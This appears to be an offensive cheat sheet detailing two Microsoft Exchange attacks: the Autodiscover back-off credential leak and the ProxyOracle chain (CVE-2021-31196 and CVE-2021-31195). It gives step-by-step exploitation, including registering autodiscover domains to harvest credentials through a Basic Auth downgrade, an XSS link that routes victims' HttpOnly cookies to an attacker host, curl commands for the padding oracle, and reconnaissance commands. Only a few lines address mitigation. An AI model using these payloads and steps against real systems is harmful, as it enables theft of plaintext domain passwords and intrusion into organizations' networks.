# Microsoft Exchange Authentication Attacks

Two classes: Autodiscover back-off credential leak (passive, protocol design flaw) and ProxyOracle (reflected XSS + AES-CBC padding oracle → recover plaintext passwords from OWA cookies).

---

## Attack 1: Exchange Autodiscover Back-Off Credential Leak

CVE: N/A (protocol design flaw)
Status: Not fully fixed — mitigations available

### Overview

Back-off algorithm strips subdomains progressively. `user@company.example.com`: tries `autodiscover.company.example.com` → `autodiscover.example.com` → `autodiscover.com` — sending Windows domain credentials to whoever controls TLD domain. Register `autodiscover.{TLD}`, run HTTPS listener → credentials arrive w/o single attack packet to target.

### Autodiscover Back-Off Algorithm

1. Parse email: `user@company.example.com`
2. Try: `https://autodiscover.company.example.com/autodiscover/autodiscover.xml`
3. Fail → try: `https://autodiscover.example.com/autodiscover/autodiscover.xml`
4. Fail → try: `https://autodiscover.com/autodiscover/autodiscover.xml` **(CREDENTIAL LEAK)**
5. Many clients send pre-authenticated requests — `Authorization` header populated before server responds

### "Ol' Switcheroo" Downgrade Attack

1. Client connects to attacker's Autodiscover domain
2. Attacker returns `HTTP 401` with `WWW-Authenticate: Basic`
3. Client downgrades to HTTP Basic Auth
4. Credentials sent in cleartext Base64

### Affected Clients

- Microsoft Outlook (all versions, including Mac)
- Windows Mail (`microsoft.windowscommunicationsapps`)
- Apple Mail / macOS `accountsd`
- Samsung built-in email client (older devices)

### Exploitation Technique

**Step 1: Register TLD Domains**
```
autodiscover.com.br  autodiscover.fr  autodiscover.uk
autodiscover.in  autodiscover.com.cn  autodiscover.{TLD}
```
Full TLD list: https://data.iana.org/TLD/tlds-alpha-by-domain.txt

**Step 2: HTTPS Server with Valid Certificate**
```bash
certbot certonly --standalone -d autodiscover.example.tld
# Configure to log all requests including Authorization headers
# Return HTTP 401 with Basic challenge for downgrade
```

**Step 3: Auth Downgrade Response**
```
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="autodiscover"
```

**Step 4: Harvest Credentials**
```bash
# Credentials arrive as Base64-encoded Authorization headers
echo "dXNlckBjb21wYW55LmNvbTpQQHNzdzByZA==" | base64 -d
# user@company.com:P@ssw0rd
```

### Reconnaissance

```bash
dig autodiscover.target.example.com CNAME
dig _autodiscover._tcp.target.example.com SRV
curl -v https://autodiscover.target.example.com/autodiscover/autodiscover.xml
```

### Notes

- Protocol design flaw — affects all Exchange-compatible clients implementing standard back-off
- Passive attack: no packets sent to target; credentials arrive at attacker's server
- Captured creds = Windows domain credentials (AD, VPN, RDP, all AD-integrated services)
- Mitigation: block `autodiscover.{TLD}` at firewall/DNS, disable Basic Auth on Exchange, enforce NTLM/OAuth/Kerberos

---

## Attack 2: ProxyOracle — Padding Oracle + XSS Chain to Recover Plaintext Password

CVE: CVE-2021-31196 (Padding Oracle) + CVE-2021-31195 (Reflected XSS)
Fixed: Microsoft Exchange July 2021 Cumulative Updates
Part of: Orange Tsai's Exchange attack surface series (ProxyLogon, ProxyOracle, ProxyShell)

### Overview

OWA FBA stores username+password in encrypted cookies (`cadata`, `cadataKey`, `cadataIV`). Decryption logic leaks padding oracle: `CryptographicException` → `reason=0`; valid padding + failed auth → `reason=2` → block-by-block plaintext recovery w/o AES key.

HttpOnly cookie theft via XSS in `/owa/auth/frowny.aspx` chained with ProxyLogon SSRF cookie trick — front-end proxies victim requests through attacker server → all headers including HttpOnly cookies captured. One-click.

### FBA Cookie Encryption Structure

```
@key      = GetServerSSLCert().GetPrivateKey()
cadataSig = RSA(@key).Encrypt("Fba Rocks!")
cadataIV  = RSA(@key).Encrypt(GetRandomBytes(16))
cadataKey = RSA(@key).Encrypt(GetRandomBytes(16))
cadataTTL = AES_CBC(cadataKey, cadataIV).Encrypt(@timestamp)
@blob     = "Basic " + ToBase64String(UserName + ":" + Password)
cadata    = AES_CBC(cadataKey, cadataIV).Encrypt(@blob)
```

IV and KEY RSA-encrypted with server's SSL private key — cannot decrypt directly. But AES-CBC padding oracle doesn't require key.

### CVE-2021-31196: Padding Oracle in FBA Cookie Decryption

```csharp
try {
    byte[] array5 = Convert.FromBase64String(text);  // cadata
    bytes2 = cryptoTransform2.TransformFinalBlock(array5, 0, array5.Length);
} catch (CryptographicException ex8) {
    // Padding error → return immediately, reason=0
    return;
}
// Decryption succeeded → auth → fails → redirect with reason=2
```

Oracle signal:
- **`reason=0`** → padding error (bad ciphertext modification)
- **`reason=2`** → valid padding (correct padding, credentials don't match)

**UTF-16 note:** C# uses UTF-16. First 12 bytes of `cadata` plaintext always `B\x00a\x00s\x00i\x00c\x00 \x00` ("Basic " in UTF-16). First AES block (16 bytes) can't be fully recovered via XOR → first 1.5 chars of username irrecoverable.

### CVE-2021-31195: Reflected XSS in frowny.aspx

```
https://exchange.target.example.com/owa/auth/frowny.aspx
  ?app=people&et=ServerError&esrc=MasterPage
  &te=\
  &refurl=}}};alert(document.domain)//
```

`\` in `te` escapes from JSON string context; `refurl` injects arbitrary JS.

### HttpOnly Cookie Bypass via SSRF Proxying

FBA cookies marked HttpOnly → JS can't read directly. Bypass reuses ProxyLogon SSRF (CVE-2021-26855):

1. XSS injects SSRF cookie `X-AnonResource-Backend=attacker.com` into victim's browser
2. Exchange front-end proxies victim's subsequent requests to `attacker.com`
3. Attacker receives all HTTP headers — **including HttpOnly cookies**
4. Capture `cadata`, `cadataKey`, `cadataIV`, `cadataTTL`, `cadataSig`

Padding oracle runs offline. Victim's browser no longer required.

### Full Exploitation Chain

**Step 1: Send malicious link**
```
https://exchange.target.example.com/owa/auth/frowny.aspx?app=people&et=ServerError&esrc=MasterPage&te=\&refurl=}}};document.cookie='X-AnonResource-Backend=attacker.com';//
```

**Step 2: Capture HttpOnly cookies on attacker server**
```
Cookie: cadata=<encrypted_blob>; cadataKey=<rsa_encrypted>; cadataIV=<rsa_encrypted>; cadataTTL=<encrypted>; cadataSig=<encrypted>
```

**Step 3: Run Padding Oracle**
```bash
# reason=0 → padding error; reason=2 → valid padding
# ~256 × 16 = 4096 requests per block on average
curl -s -o /dev/null -w "%{redirect_url}" \
  -b "cadata=<modified_block>; cadataKey=<original>; cadataIV=<original>; cadataSig=<original>; cadataTTL=<original>" \
  "https://exchange.target.example.com/owa/"
# Check for reason=0 vs reason=2 in redirect URL
```

**Step 4: Recover plaintext password**

Decrypted `cadata` contains `Basic <base64(username:password)>` in UTF-16. Decode to recover plaintext Windows domain password.

### Reconnaissance

```bash
# Confirm OWA
curl -sI https://target.example.com/owa/ | grep -i "x-owa-version"

# Check frowny.aspx XSS (pre-July 2021 CU)
curl -s "https://target.example.com/owa/auth/frowny.aspx?app=people&et=ServerError&esrc=MasterPage&te=test&refurl=test"

# Check for FBA cookies
curl -v -X POST "https://target.example.com/owa/auth.owa" \
  -d "username=test&password=test"
# Look for cadata, cadataKey, cadataIV in Set-Cookie
```

### Notes

- One-click attack — recovers plaintext Windows domain password valid for AD, VPN, RDP
- Padding oracle runs offline after initial cookie capture
- First 1.5 bytes of username irrecoverable (RSA-encrypted unknown IV covers first AES block)
- SSRF cookie technique reuses ProxyLogon primitive (CVE-2021-26855)
- Related Exchange surface: ProxyLogon (CVE-2021-26855/27065), ProxyShell (CVE-2021-34473/34523/31207), ProxyToken (CVE-2021-33766)
